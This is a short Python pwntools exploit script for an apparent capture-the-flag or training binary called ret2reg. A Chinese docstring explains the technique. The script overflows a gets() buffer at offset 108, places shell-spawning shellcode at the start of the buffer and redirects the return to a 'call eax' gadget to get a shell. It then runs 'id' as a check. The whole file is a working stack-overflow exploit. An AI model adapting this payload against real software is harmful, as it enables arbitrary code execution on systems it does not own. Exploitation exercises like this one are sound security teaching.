#!/usr/bin/env python3
"""ret2reg：程序把 gets 的返回值（缓冲区地址）留在 eax 里，直接跳到 call eax。

进阶题：不依赖程序里的任何 system、也不依赖返回地址指向固定缓冲区，
而是利用“寄存器里已经存着可控数据地址”这一条件。
"""
from pwn import *

context.log_level = "info"
context.arch = "i386"
context.os = "linux"

BIN = "./bin/ret2reg"
OFFSET = 108

elf = ELF(BIN)
shellcode = asm(shellcraft.sh())
call_eax = next(elf.search(b"\xff\xd0", executable=True))   # call eax

log.success("call eax = %#x, shellcode = %d bytes" % (call_eax, len(shellcode)))
log.info("gets() leaves the buffer address in eax: that is the stack input")

payload = shellcode.ljust(OFFSET, b"\x90") + p32(call_eax)

p = process(BIN)
p.recv(timeout=0.3)
p.sendline(payload)

p.sendline(b"id; echo RET2REG_OK")
print(p.recvall(timeout=2).decode("utf-8", "replace"))
